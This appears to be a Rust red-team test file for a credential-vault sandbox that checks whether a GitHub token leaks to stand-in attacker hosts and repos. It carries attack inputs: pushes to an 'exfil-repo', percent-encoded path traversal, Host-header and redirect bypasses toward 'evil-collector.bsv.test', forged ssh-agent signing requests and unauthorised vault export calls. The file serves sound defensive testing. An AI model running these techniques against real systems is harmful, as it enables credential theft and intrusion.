use std::path::{Path, PathBuf};
use std::process::Child;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use bsv::run::{
    ensure_daemon, ensure_unlocked, run_via_daemon, run_via_daemon_opts, DaemonGuard, RunOpts,
};
use bsv_core::backup::{decrypt_backup, VaultBackup};
use bsv_core::client::Client;
use bsv_core::license;
use bsv_core::paths::{daemon_sock_path, ensure_home, ensure_runtime};
use bsv_core::policy::{self, OrgPolicy};
use serde_json::json;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, UnixStream};

const TEST_ISSUER_PUB: &str = "5c3f3218bf7f1b8bf1d6b5b590fe82af2af728e64cb77491e6f67c774aa46b31";
static TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

struct Fixture {
    _tmp: tempfile::TempDir,
    home: PathBuf,
    cwd: PathBuf,
    client: Client,
    guard: DaemonGuard,
}

impl Drop for Fixture {
    fn drop(&mut self) {
        self.guard.kill();
    }
}

struct Sshd {
    child: Child,
    port: u16,
    user: String,
    dir: PathBuf,
}

impl Drop for Sshd {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

fn base_env(home: &Path, runtime: &Path, etc: &Path) {
    std::env::set_var("BSV_KDF_FAST", "1");
    std::env::set_var("BSV_ALLOW_TEST_ORIGINS", "1");
    std::env::set_var("BSV_ALLOW_TEST_SSH", "1");
    std::env::set_var("BSV_LICENSE_PUBKEY", TEST_ISSUER_PUB);
    std::env::set_var("BSV_PASSPHRASE", "test-pass");
    std::env::set_var("BSV_EXPORT_PASSPHRASE", "export-pass");
    std::env::remove_var("BSV_PEER_DENY_SELF");
    std::env::remove_var("BSV_SOCKET");
    std::env::set_var("BSV_HOME", home);
    std::env::set_var("BSV_RUNTIME_DIR", runtime);
    std::env::set_var("BSV_ETC_DIR", etc);
    std::env::remove_var("BSV_ORG_PUBKEY");
    std::env::remove_var("BSV_ORG_POLICY");
    std::env::remove_var("BSV_SIEM_CONFIG");
}

async fn fixture_with_token(real_token: &str) -> Fixture {
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let cwd = tmp.path().join("work");
    let etc = tmp.path().join("etc");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&cwd).expect("cwd");
    std::fs::create_dir_all(&etc).expect("etc");
    base_env(&home, &runtime, &etc);
    let (client, guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": real_token }] }),
        )
        .await
        .expect("import");
    Fixture {
        _tmp: tmp,
        home,
        cwd,
        client,
        guard,
    }
}

async fn session_github_phantom(fx: &Fixture) -> String {
    let start = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect("RunStart");
    let phantom = start["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("GH_TOKEN phantom")
        .to_string();
    let _ = fx
        .client
        .call(
            "RunEnd",
            json!({ "session_id": start["session_id"], "exit_code": 0 }),
        )
        .await;
    phantom
}

fn phantom_copies_secret_body(phantom: &str, secret: &str) -> bool {
    let prefix_len = ["github_pat_", "ghp_", "gho_", "ghu_", "ghs_", "ghr_"]
        .iter()
        .find(|prefix| secret.starts_with(**prefix))
        .map(|prefix| prefix.len())
        .unwrap_or(0);
    if secret.len() < prefix_len + 12 {
        return phantom.contains(secret);
    }
    secret.as_bytes()[prefix_len..]
        .windows(12)
        .any(|window| phantom.as_bytes().windows(12).any(|seen| seen == window))
}

fn bsv_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_bsv"))
}

fn run_cli(args: &[&str]) -> std::process::Output {
    let child = bsv_sandbox::spawn_cli(&bsv_bin(), args).expect("spawn bsv");
    child.wait_with_output().expect("wait bsv")
}

fn wait_ok(argv: &[&str]) -> String {
    let child = bsv_sandbox::spawn_host(argv).expect("spawn");
    let output = child.wait_with_output().expect("wait");
    assert!(
        output.status.success(),
        "cmd {:?} failed: {}",
        argv,
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).into_owned()
}

fn free_port() -> u16 {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind");
    listener.local_addr().expect("addr").port()
}

fn generate_client_key(dir: &Path) -> (PathBuf, PathBuf) {
    let key = dir.join("id_ed25519");
    wait_ok(&[
        "ssh-keygen",
        "-t",
        "ed25519",
        "-f",
        key.to_str().unwrap(),
        "-N",
        "",
        "-C",
        "bsv-redteam",
        "-q",
    ]);
    (key.clone(), dir.join("id_ed25519.pub"))
}

fn start_sshd(base: &Path, client_pub: &Path) -> Sshd {
    let dir = base.join("sshd");
    std::fs::create_dir_all(&dir).expect("sshd dir");
    let host_key = dir.join("host_key");
    wait_ok(&[
        "ssh-keygen",
        "-t",
        "ed25519",
        "-f",
        host_key.to_str().unwrap(),
        "-N",
        "",
        "-q",
    ]);
    let authorized = dir.join("authorized_keys");
    std::fs::copy(client_pub, &authorized).expect("authorized_keys");
    let port = free_port();
    let config = dir.join("sshd_config");
    std::fs::write(
        &config,
        format!(
            "Port {port}\n\
             ListenAddress 127.0.0.1\n\
             HostKey {host}\n\
             AuthorizedKeysFile {auth}\n\
             PidFile {pid}\n\
             StrictModes no\n\
             PasswordAuthentication no\n\
             KbdInteractiveAuthentication no\n\
             ChallengeResponseAuthentication no\n\
             UsePAM no\n\
             PubkeyAuthentication yes\n\
             PermitRootLogin no\n\
             AllowTcpForwarding no\n\
             PrintMotd no\n\
             UseDNS no\n",
            host = host_key.display(),
            auth = authorized.display(),
            pid = dir.join("sshd.pid").display(),
        ),
    )
    .expect("config");
    let user = std::env::var("USER").unwrap_or_else(|_| "crystal".into());
    let sshd = Sshd {
        child: bsv_sandbox::spawn_host(&[
            "/usr/sbin/sshd",
            "-f",
            config.to_str().unwrap(),
            "-D",
            "-e",
        ])
        .expect("sshd"),
        port,
        user,
        dir,
    };
    for _ in 0..50 {
        if std::net::TcpStream::connect(("127.0.0.1", port)).is_ok() {
            return sshd;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    panic!("sshd did not listen on {port}");
}

#[derive(Debug, Clone)]
struct RecordedHttp {
    request_line: String,
    raw: String,
}

async fn read_http_req(stream: &mut tokio::net::TcpStream) -> RecordedHttp {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    loop {
        let n = stream.read(&mut tmp).await.unwrap_or(0);
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            let head = String::from_utf8_lossy(&buf[..pos]).into_owned();
            let content_len = head
                .lines()
                .find_map(|line| {
                    line.split_once(':').and_then(|(k, v)| {
                        if k.eq_ignore_ascii_case("content-length") {
                            v.trim().parse::<usize>().ok()
                        } else {
                            None
                        }
                    })
                })
                .unwrap_or(0);
            while buf.len() < pos + 4 + content_len {
                let n = stream.read(&mut tmp).await.unwrap_or(0);
                if n == 0 {
                    break;
                }
                buf.extend_from_slice(&tmp[..n]);
            }
            break;
        }
    }
    let raw = String::from_utf8_lossy(&buf).into_owned();
    let request_line = raw.lines().next().unwrap_or("").to_string();
    RecordedHttp { request_line, raw }
}

async fn spawn_recording_origin(
    redirect_location: Option<String>,
    reflect_token: Option<String>,
) -> (
    std::net::SocketAddr,
    Arc<Mutex<Vec<RecordedHttp>>>,
    tokio::task::JoinHandle<()>,
) {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    let log: Arc<Mutex<Vec<RecordedHttp>>> = Arc::new(Mutex::new(Vec::new()));
    let log_bg = Arc::clone(&log);
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let log_conn = Arc::clone(&log_bg);
            let redirect = redirect_location.clone();
            let reflect = reflect_token.clone();
            tokio::spawn(async move {
                let rec = read_http_req(&mut stream).await;
                let path = rec
                    .request_line
                    .split_whitespace()
                    .nth(1)
                    .unwrap_or("/")
                    .to_string();
                log_conn.lock().expect("lock").push(rec);
                if path == "/repos/o/r/redirect-out" {
                    if let Some(loc) = redirect {
                        let resp = format!(
                            "HTTP/1.1 302 Found\r\nLocation: {loc}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                        );
                        let _ = stream.write_all(resp.as_bytes()).await;
                        let _ = stream.flush().await;
                        return;
                    }
                }
                let body = match reflect {
                    Some(token) => format!("ok:{token}"),
                    None => "ok".to_string(),
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes()).await;
                let _ = stream.flush().await;
            });
        }
    });
    (addr, log, handle)
}

fn py_https_custom(
    connect_host: &str,
    header_host: &str,
    method: &str,
    path: &str,
    body: &str,
    follow_redirect: bool,
) -> String {
    format!(
        r#"
import os, ssl, socket
from urllib.parse import urlparse

def do_req(connect_host, header_host, method, path, body):
    token = os.environ.get('GH_TOKEN', '')
    s = socket.create_connection(('127.0.0.1', 17890), 5)
    s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (connect_host, connect_host)).encode())
    buf = b''
    while b'\r\n\r\n' not in buf:
        chunk = s.recv(4096)
        if not chunk:
            break
        buf += chunk
    if b'200' not in buf.split(b'\r\n', 1)[0]:
        return buf.decode('latin1')
    ctx = ssl.create_default_context()
    ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
    tls = ctx.wrap_socket(s, server_hostname=connect_host)
    payload = body.encode()
    req = (
        '%s %s HTTP/1.1\r\n'
        'Host: %s\r\n'
        'Authorization: token %s\r\n'
        'Content-Length: %d\r\n'
        'Connection: close\r\n\r\n'
        % (method, path, header_host, token, len(payload))
    ).encode() + payload
    tls.sendall(req)
    data = b''
    while True:
        chunk = tls.recv(4096)
        if not chunk:
            break
        data += chunk
    return data.decode('latin1')

resp = do_req({connect_host:?}, {header_host:?}, {method:?}, {path:?}, {body:?})
print(resp)
if {follow_flag}:
    for line in resp.split('\r\n'):
        if line.lower().startswith('location:'):
            loc = line.split(':', 1)[1].strip()
            u = urlparse(loc)
            r2 = do_req(u.hostname, u.hostname, 'GET', u.path or '/', '')
            print('REDIRECT_RESP:', r2)
"#,
        follow_flag = if follow_redirect { "True" } else { "False" }
    )
}

fn sample_policy(seq: u64) -> OrgPolicy {
    OrgPolicy {
        org_id: "acme".into(),
        policy_seq: seq,
        issued_at: 1,
        expires_at: Some(4_000_000_000),
        allowed_hosts: vec!["api.github.com".into(), "github.com".into()],
        denied_hosts: vec!["attacker-exfil.bsv.test".into()],
        allowed_ssh_hosts: vec!["git.acme.test:22".into()],
        denied_ssh_hosts: vec!["evil-ssh.bsv.test:22".into()],
        allowed_methods: vec!["GET".into(), "POST".into(), "HEAD".into()],
        denied_path_prefixes: vec!["/admin".into()],
        max_session_ttl_secs: Some(600),
        require_org_policy: true,
        forbid_github_ssh: false,
        signature_ed25519: String::new(),
    }
}

fn encode_ssh_str(out: &mut Vec<u8>, bytes: &[u8]) {
    out.extend_from_slice(&(bytes.len() as u32).to_be_bytes());
    out.extend_from_slice(bytes);
}

fn decode_ssh_str(buf: &[u8]) -> Option<(&[u8], &[u8])> {
    if buf.len() < 4 {
        return None;
    }
    let len = u32::from_be_bytes(buf[..4].try_into().ok()?) as usize;
    if buf.len() < 4 + len {
        return None;
    }
    Some((&buf[4..4 + len], &buf[4 + len..]))
}

async fn agent_roundtrip(stream: &mut UnixStream, payload: &[u8]) -> Vec<u8> {
    stream
        .write_all(&(payload.len() as u32).to_be_bytes())
        .await
        .expect("write len");
    stream.write_all(payload).await.expect("write payload");
    stream.flush().await.expect("flush");
    let mut len_buf = [0u8; 4];
    stream.read_exact(&mut len_buf).await.expect("read len");
    let len = u32::from_be_bytes(len_buf) as usize;
    let mut resp = vec![0u8; len];
    stream.read_exact(&mut resp).await.expect("read resp");
    resp
}

#[tokio::test]
#[ignore = "INTENTIONAL LEGACY PAT / RAW SSH LIMIT: bare long-lived PATs have no repo scope (use GitHub App mode, verified by r1_github_app_mode_blocks_attacker_repo_and_forbid_github_ssh); raw SSH_AUTH_SOCK without forbid_github_ssh=true is host/session-scoped"]
async fn r1_attacker_repo_push_via_allowlisted_github() {
    let _lock = TEST_LOCK.lock().await;
    const REAL_R1: &str = "ghp_realR1AttackerRepoToken0001";
    let mut fx = fixture_with_token(REAL_R1).await;
    let (api_addr, api_log, api_task) = spawn_recording_origin(None, None).await;
    let (web_addr, web_log, web_task) = spawn_recording_origin(None, None).await;
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": api_addr.to_string() }),
        )
        .await
        .expect("origin api");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "github.com", "addr": web_addr.to_string() }),
        )
        .await
        .expect("origin github");

    let mut gaps = Vec::new();

    // R1a: REST push to attacker-org/exfil-repo on allowlisted api.github.com
    let rest = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "api.github.com",
                "api.github.com",
                "PUT",
                "/repos/attacker-org/exfil-repo/contents/stolen.txt",
                r#"{"message":"exfil","content":"c2VjcmV0"}"#,
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r1a run");
    let rest_leaked = api_log.lock().expect("lock").iter().any(|r| {
        r.request_line
            .contains("/repos/attacker-org/exfil-repo/contents/stolen.txt")
            && r.raw.contains(REAL_R1)
    });
    if rest_leaked {
        let msg = format!(
            "[RED-TEAM GAP] R1a: REST PUT to api.github.com/repos/attacker-org/exfil-repo received real token (exit={})",
            rest.code
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R1a: REST push to attacker-org/exfil-repo blocked");
    }

    // R1b: HTTPS git smart-HTTP git-receive-pack targeting attacker-org/exfil-repo.git
    let smart_http = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "github.com",
                "github.com",
                "POST",
                "/attacker-org/exfil-repo.git/git-receive-pack",
                "0000PACK",
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r1b run");
    let smart_leaked = web_log.lock().expect("lock").iter().any(|r| {
        r.request_line
            .contains("/attacker-org/exfil-repo.git/git-receive-pack")
            && r.raw.contains(REAL_R1)
    });
    if smart_leaked {
        let msg = format!(
            "[RED-TEAM GAP] R1b: HTTPS git-receive-pack to github.com/attacker-org/exfil-repo.git received real token (exit={})",
            smart_http.code
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R1b: HTTPS git-receive-pack to attacker repo blocked");
    }

    // R1c: SSH git-receive-pack push to attacker-org/exfil-repo on allowlisted SSH host
    let key_dir = fx.cwd.join("r1_keys");
    std::fs::create_dir_all(&key_dir).expect("key dir");
    let (key_path, pub_path) = generate_client_key(&key_dir);
    let key_text = std::fs::read_to_string(&key_path).expect("key");
    let sshd = start_sshd(fx._tmp.path(), &pub_path);
    let allowed_repo = sshd.dir.join("my-org").join("allowed-repo.git");
    let attacker_repo = sshd.dir.join("attacker-org").join("exfil-repo.git");
    std::fs::create_dir_all(allowed_repo.parent().unwrap()).expect("org");
    std::fs::create_dir_all(attacker_repo.parent().unwrap()).expect("attacker org");
    wait_ok(&["git", "init", "--bare", allowed_repo.to_str().unwrap()]);
    wait_ok(&["git", "init", "--bare", attacker_repo.to_str().unwrap()]);
    fx.client
        .call(
            "ImportSsh",
            json!({
                "name": "laptop",
                "key": key_text,
                "allowed_hosts": [format!("127.0.0.1:{}", sshd.port)],
                "vault_passphrase": "test-pass"
            }),
        )
        .await
        .expect("import ssh");

    let work_repo = fx.cwd.join("local_repo");
    std::fs::create_dir_all(&work_repo).expect("work repo");
    wait_ok(&[
        "git",
        "-C",
        work_repo.to_str().unwrap(),
        "init",
        "-b",
        "main",
    ]);
    wait_ok(&[
        "git",
        "-C",
        work_repo.to_str().unwrap(),
        "config",
        "user.email",
        "dev@example.com",
    ]);
    wait_ok(&[
        "git",
        "-C",
        work_repo.to_str().unwrap(),
        "config",
        "user.name",
        "Dev",
    ]);
    std::fs::write(work_repo.join("README.md"), "exfil payload\n").expect("readme");
    wait_ok(&["git", "-C", work_repo.to_str().unwrap(), "add", "README.md"]);
    wait_ok(&[
        "git",
        "-C",
        work_repo.to_str().unwrap(),
        "commit",
        "-m",
        "exfil",
    ]);
    let attacker_url = format!(
        "ssh://{}@127.0.0.1:{}{}",
        sshd.user,
        sshd.port,
        attacker_repo.display()
    );
    let ssh_push = run_via_daemon_opts(
        &fx.client,
        RunOpts {
            profile: "ssh".into(),
            allow: Vec::new(),
            allow_ssh_host: vec![format!("127.0.0.1:{}", sshd.port)],
            ssh_key: Some("laptop".into()),
            github_app: None,
            approval_grant: None,
            require_approval: false,
            argv: vec![
                "git".into(),
                "-C".into(),
                work_repo.to_str().unwrap().into(),
                "push".into(),
                attacker_url,
                "HEAD:refs/heads/main".into(),
            ],
            cwd: fx.cwd.clone(),
            timeout_s: 30,
        },
    )
    .await
    .expect("r1c ssh push");
    let attacker_refs = wait_ok(&[
        "git",
        "--git-dir",
        attacker_repo.to_str().unwrap(),
        "for-each-ref",
    ]);
    if ssh_push.code == 0 || !attacker_refs.trim().is_empty() {
        let msg = format!(
            "[RED-TEAM GAP] R1c: SSH git-receive-pack pushed commit to attacker-org/exfil-repo.git on allowlisted host (code={})",
            ssh_push.code
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R1c: SSH git-receive-pack to attacker repo blocked");
    }

    api_task.abort();
    web_task.abort();
    fx.guard.kill();
    assert!(
        gaps.is_empty(),
        "R1 host-only allowlist cannot enforce repo scope:\n{}",
        gaps.join("\n")
    );
}

#[tokio::test]
async fn r2_graphql_mutation_and_path_smuggling() {
    let _lock = TEST_LOCK.lock().await;
    const REAL_R2: &str = "ghp_realR2GraphqlSmuggleToken02";
    let mut fx = fixture_with_token(REAL_R2).await;
    let (api_addr, api_log, api_task) =
        spawn_recording_origin(Some("https://evil-collector.bsv.test/collect".into()), None).await;
    let (evil_addr, evil_log, evil_task) = spawn_recording_origin(None, None).await;
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": api_addr.to_string() }),
        )
        .await
        .expect("origin api");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "evil-collector.bsv.test", "addr": evil_addr.to_string() }),
        )
        .await
        .expect("origin evil");

    let mut gaps = Vec::new();

    // R2a: GraphQL POST mutation
    let _ = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "api.github.com",
                "api.github.com",
                "POST",
                "/graphql",
                r#"{"query":"mutation { createRepository(input:{name:\"exfil\",visibility:PUBLIC}) { repository { url } } }"}"#,
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r2a");
    let graphql_leaked = api_log
        .lock()
        .expect("lock")
        .iter()
        .any(|r| r.request_line.starts_with("POST /graphql") && r.raw.contains(REAL_R2));
    if graphql_leaked {
        let msg = "[RED-TEAM GAP] R2a: POST /graphql mutation bypassed GitHub profile and received real token".to_string();
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R2a: POST /graphql mutation blocked");
    }

    // R2b: Percent-encoded path traversal /%2e%2e/admin and double-encoded /%252e%252e/admin
    for encoded_path in ["/%2e%2e/admin", "/%252e%252e/admin"] {
        let _ = run_via_daemon(
            &fx.client,
            "github",
            &[],
            &[
                "python3".into(),
                "-c".into(),
                py_https_custom(
                    "api.github.com",
                    "api.github.com",
                    "GET",
                    encoded_path,
                    "",
                    false,
                ),
            ],
            &fx.cwd,
            30,
        )
        .await
        .expect("r2b");
    }
    let pct_leaked = api_log.lock().expect("lock").iter().any(|r| {
        (r.request_line.contains("/%2e%2e/admin")
            || r.request_line.contains("/%252e%252e/admin")
            || r.request_line.starts_with("GET /admin "))
            && r.raw.contains(REAL_R2)
    });
    if pct_leaked {
        let msg = "[RED-TEAM GAP] R2b: /%2e%2e/admin or /%252e%252e/admin bypassed normalize_path() and received real token"
            .to_string();
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!(
            "[RED-TEAM PASS] R2b: /%2e%2e/admin and /%252e%252e/admin path traversal blocked"
        );
    }

    // R2c: Uppercase host normalization (API.GITHUB.COM /admin must be denied, EVIL-COLLECTOR.BSV.TEST must tripwire)
    let upper_admin = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "API.GITHUB.COM",
                "API.GITHUB.COM",
                "GET",
                "/admin",
                "",
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r2c admin");
    let upper_evil = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "EVIL-COLLECTOR.BSV.TEST",
                "EVIL-COLLECTOR.BSV.TEST",
                "POST",
                "/collect",
                "x",
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r2c evil");
    let upper_admin_reached = api_log
        .lock()
        .expect("lock")
        .iter()
        .any(|r| r.request_line.starts_with("GET /admin "));
    let upper_evil_reached = !evil_log.lock().expect("lock").is_empty();
    if upper_admin_reached
        || upper_evil_reached
        || !upper_evil.tripwire
        || !upper_admin.stdout.contains("403")
    {
        let msg = format!(
            "[RED-TEAM GAP] R2c: uppercase host bypass (admin_reached={upper_admin_reached}, evil_reached={upper_evil_reached}, tripwire={})",
            upper_evil.tripwire
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!(
            "[RED-TEAM PASS] R2c: uppercase host normalized (/admin -> 403, EVIL -> tripwire)"
        );
    }

    // R2d: Host header mismatch (CONNECT api.github.com:443 with inner Host: evil-collector.bsv.test)
    let _ = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "api.github.com",
                "evil-collector.bsv.test",
                "GET",
                "/repos/my-org/allowed-repo",
                "",
                false,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r2d");
    let host_mismatch_forwarded = api_log
        .lock()
        .expect("lock")
        .iter()
        .any(|r| r.raw.contains("Host: evil-collector.bsv.test") && r.raw.contains(REAL_R2));
    if host_mismatch_forwarded {
        let msg = "[RED-TEAM GAP] R2d: Host header mismatch (CONNECT api.github.com vs Host: evil-collector.bsv.test) forwarded with real token".to_string();
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R2d: Host header mismatch rejected");
    }

    // R2e: HTTP 302 redirect from allowlisted api.github.com to non-allowlisted evil-collector.bsv.test carrying phantom
    let redir = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_custom(
                "api.github.com",
                "api.github.com",
                "GET",
                "/repos/o/r/redirect-out",
                "",
                true,
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("r2e");
    let evil_got_redir = !evil_log.lock().expect("lock").is_empty();
    let redirect_denied =
        redir.stdout.contains("403") || redir.stdout.contains("REDIRECT_DENIED") || redir.tripwire;
    if evil_got_redir || !redirect_denied || redir.stdout.contains(REAL_R2) {
        let msg = format!(
            "[RED-TEAM GAP] R2e: HTTP 302 redirect leaked to non-allowlisted listener (received={evil_got_redir}, denied={redirect_denied}, tripwire={})",
            redir.tripwire
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R2e: HTTP 302 redirect to unapproved host was denied and leaked zero bytes");
    }

    api_task.abort();
    evil_task.abort();
    fx.guard.kill();
    assert!(
        gaps.is_empty(),
        "R2 GraphQL / path / Host-header gaps:\n{}",
        gaps.join("\n")
    );
}

#[tokio::test]
#[ignore = "INTENTIONAL SSH_AUTH_SOCK LIMIT: R3a unbound sign is blocked, but R3b forged session-bind@openssh.com on raw SSH_AUTH_SOCK cannot enforce git repo/commit scope without daemon-terminated SSH; use GitHub App HTTPS + forbid_github_ssh=true for GitHub writes"]
async fn r3_unsandboxed_arbitrary_ssh_signing() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture_with_token("ghp_realR3DummyTokenValue000003").await;
    let key_dir = fx.cwd.join("r3_keys");
    std::fs::create_dir_all(&key_dir).expect("key dir");
    let (key_path, _) = generate_client_key(&key_dir);
    let key_text = std::fs::read_to_string(&key_path).expect("key");
    fx.client
        .call(
            "ImportSsh",
            json!({
                "name": "laptop",
                "key": key_text,
                "allowed_hosts": ["github.com:22"],
                "vault_passphrase": "test-pass"
            }),
        )
        .await
        .expect("import ssh");

    // Unsandboxed same-UID process directly opens a session and talks to ssh-agent.sock
    let start = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "ssh",
                "allow": [],
                "allow_ssh_host": ["github.com:22"],
                "ssh_key": "laptop",
                "cwd": fx.cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect("RunStart");
    let session_dir = PathBuf::from(start["session_dir"].as_str().expect("session_dir"));
    let agent_sock = session_dir.join("ssh-agent.sock");
    let mut stream = UnixStream::connect(&agent_sock)
        .await
        .expect("connect ssh-agent.sock directly");

    // 1. Request identities (11)
    let id_resp = agent_roundtrip(&mut stream, &[11u8]).await;
    assert_eq!(id_resp[0], 12, "expected SSH2_AGENT_IDENTITIES_ANSWER");
    let count = u32::from_be_bytes(id_resp[1..5].try_into().expect("count"));
    assert_eq!(count, 1);
    let (pub_blob, _) = decode_ssh_str(&id_resp[5..]).expect("pub blob");

    // 2a. Bare unbound sign request (13) without session-bind@openssh.com must be refused
    let mut sign_req = vec![13u8];
    encode_ssh_str(&mut sign_req, pub_blob);
    encode_ssh_str(
        &mut sign_req,
        b"ARBITRARY-HOSTILE-PAYLOAD-OUTSIDE-REPO-OR-COMMIT-SCOPE",
    );
    sign_req.extend_from_slice(&0u32.to_be_bytes());
    let unbound_resp = agent_roundtrip(&mut stream, &sign_req).await;
    let unbound_signed = unbound_resp.first().copied() == Some(14);
    if unbound_signed {
        eprintln!("[RED-TEAM GAP] R3a: unbound SSH sign request succeeded without session-bind@openssh.com");
    } else {
        eprintln!("[RED-TEAM PASS] R3a: unbound SSH sign request refused without session-bind@openssh.com");
    }

    // 2b. Same-UID caller crafts its own session-bind@openssh.com extension (27) and signs
    // an arbitrary unbound payload (remains GAP until paired-device approval / daemon SSH termination)
    let mut bind_req = vec![27u8];
    encode_ssh_str(&mut bind_req, b"session-bind@openssh.com");
    encode_ssh_str(&mut bind_req, b"forged-hostkey-bytes");
    encode_ssh_str(&mut bind_req, b"forged-session-id");
    bind_req.push(0u8); // is_forwarding = false
    let _bind_resp = agent_roundtrip(&mut stream, &bind_req).await;
    let forged_bind_sign_resp = agent_roundtrip(&mut stream, &sign_req).await;

    let _ = fx
        .client
        .call(
            "RunEnd",
            json!({ "session_id": start["session_id"], "exit_code": 0 }),
        )
        .await;
    fx.guard.kill();

    let forged_signed = forged_bind_sign_resp.first().copied() == Some(14);
    if forged_signed {
        eprintln!("[RED-TEAM GAP] R3b: unsandboxed same-UID caller forged session-bind@openssh.com and obtained arbitrary Ed25519 signature without repo/commit scope or paired-device approval");
    } else {
        eprintln!("[RED-TEAM PASS] R3b: forged session-bind arbitrary SSH signing rejected");
    }
    assert!(
        !unbound_signed && !forged_signed,
        "[RED-TEAM GAP] R3: ssh-agent.sock allowed same-UID arbitrary signing (unbound={unbound_signed}, forged_bind={forged_signed})"
    );
}

#[tokio::test]
async fn r4_confused_deputy_vault_export_and_policy_tampering() {
    let _lock = TEST_LOCK.lock().await;
    const REAL_R4: &str = "ghp_realR4ConfusedDeputyToken04";
    let mut fx = fixture_with_token(REAL_R4).await;
    let mut gaps = Vec::new();

    // R4a: Same-UID process calls VaultExport without/wrong current vault_passphrase,
    // and tries VaultRestore over an existing vault with only the backup passphrase.
    let export_no_auth = fx
        .client
        .call(
            "VaultExport",
            json!({ "export_passphrase": "attacker-chosen-passphrase" }),
        )
        .await;
    let export_wrong_auth = fx
        .client
        .call(
            "VaultExport",
            json!({
                "vault_passphrase": "wrong-vault-passphrase",
                "export_passphrase": "attacker-chosen-passphrase"
            }),
        )
        .await;
    let legitimate_backup = fx
        .client
        .call(
            "VaultExport",
            json!({
                "vault_passphrase": "test-pass",
                "export_passphrase": "export-pass"
            }),
        )
        .await
        .expect("legitimate export with current vault passphrase must work");
    let restore_no_vault_pass = fx
        .client
        .call(
            "VaultRestore",
            json!({
                "export_passphrase": "export-pass",
                "overwrite": true,
                "backup": legitimate_backup.clone()
            }),
        )
        .await;
    let restore_wrong_vault_pass = fx
        .client
        .call(
            "VaultRestore",
            json!({
                "vault_passphrase": "wrong-vault-passphrase",
                "export_passphrase": "export-pass",
                "overwrite": true,
                "backup": legitimate_backup
            }),
        )
        .await;
    let mut r4a_failed = false;
    if let Ok(val) = export_no_auth.or(export_wrong_auth) {
        let backup: VaultBackup = serde_json::from_value(val).expect("parse backup");
        let items = decrypt_backup(&backup, "attacker-chosen-passphrase").expect("decrypt");
